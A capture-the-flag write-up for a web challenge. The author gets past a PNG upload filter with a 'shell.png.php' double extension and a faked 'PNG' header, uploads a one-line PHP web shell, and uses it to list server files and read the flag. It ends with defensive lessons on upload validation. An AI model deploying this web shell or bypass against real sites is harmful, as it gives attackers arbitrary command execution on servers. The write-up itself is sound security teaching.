# Trickster — CyLab Academy (Web, Medium)

## Challenge
A website called "PNG processing app" that lets you upload PNG images. The goal
is to get past the upload checks, upload a file that runs code, and use it to
read the flag from the server.

## Approach
First I looked at the page. It has a simple upload form. In the page source the
form has `accept=".png"`, but this only limits the file picker in the browser, so
I can still send any file with Burp.

Then I checked `robots.txt`. It listed two paths the site did not want indexed:
`/instructions.txt` and `/uploads/`. The `/uploads/` path is where uploaded files
are stored. I opened `/instructions.txt`, and it described exactly how the server
checks an uploaded file:

1. the file name must contain ".png"
2. the first bytes must be the PNG magic bytes (`50 4E 47` = the text "PNG")

![Reading /instructions.txt to learn the server checks](../../images/trickster-1.png)

Both checks are weak:

- The name check only **looks for** ".png" in the name. It does not check that the
  name **ends** with .png. So a file named `shell.png.php` passes the check, but
  the server still runs it as PHP because the last extension is `.php`.
- The magic bytes check only looks at the start of the file. So I can put `PNG`
  at the top and my PHP code after it. PHP ignores anything outside the
  `<?php ?>` tags, so the code still runs.

## Solution
**Step 1 — Build the file.**
I uploaded a normal image first to capture the request, then sent it to Burp
Repeater and changed two things: the file name to `shell.png.php`, and the file
content to a PNG header followed by a small web shell:

```
PNG
<?php system($_GET['cmd']); ?>
```

This web shell runs any system command I pass in the `cmd` parameter. (One small
trap: in Burp Repeater the real target is set separately from the `Host` header,
so I had to point the target at the current instance's host and port before
sending.)

The server replied "File uploaded successfully and is a valid PNG file", so both
checks were bypassed.

**Step 2 — Run commands.**
Uploaded files are stored in `/uploads/`, so I opened my file in the browser and
added a command:

```
/uploads/shell.png.php?cmd=ls
```

It returned a file listing, which means my code was running on the server.

**Step 3 — Find the flag.**
I explored the server with my web shell:

- `cmd=ls /` showed a normal Linux system.
- `cmd=env` showed the web root was `/var/www/html`.
- `cmd=ls -la /var/www/html` showed a file with a random name:
  `MQ4WCNZUHFQTI.txt`.

I read that file and got the flag:

```
/uploads/shell.png.php?cmd=cat /var/www/html/MQ4WCNZUHFQTI.txt
```

![Running the web shell and reading the flag file](../../images/trickster-2.png)

## Flag
`academy{...}`

## What I learned
File upload checks must be strict and done on the server. The two mistakes here
were:

1. **Checking the extension as a substring.** The server should check the **last**
   extension, not just whether ".png" appears somewhere. A safe approach is an
   allow-list of exact extensions and renaming the file to a safe name chosen by
   the server.
2. **Trusting only the magic bytes.** The start of a file is easy to fake, so
   "it starts with PNG" does not mean the file is a safe image.

The most important fix is that uploaded files should never be stored where the
server can execute them. If `/uploads/` could not run PHP, the web shell would do
nothing even after both checks were bypassed. This is the same defense-in-depth
idea from my web app audit: one weak check should not lead straight to full code
execution.
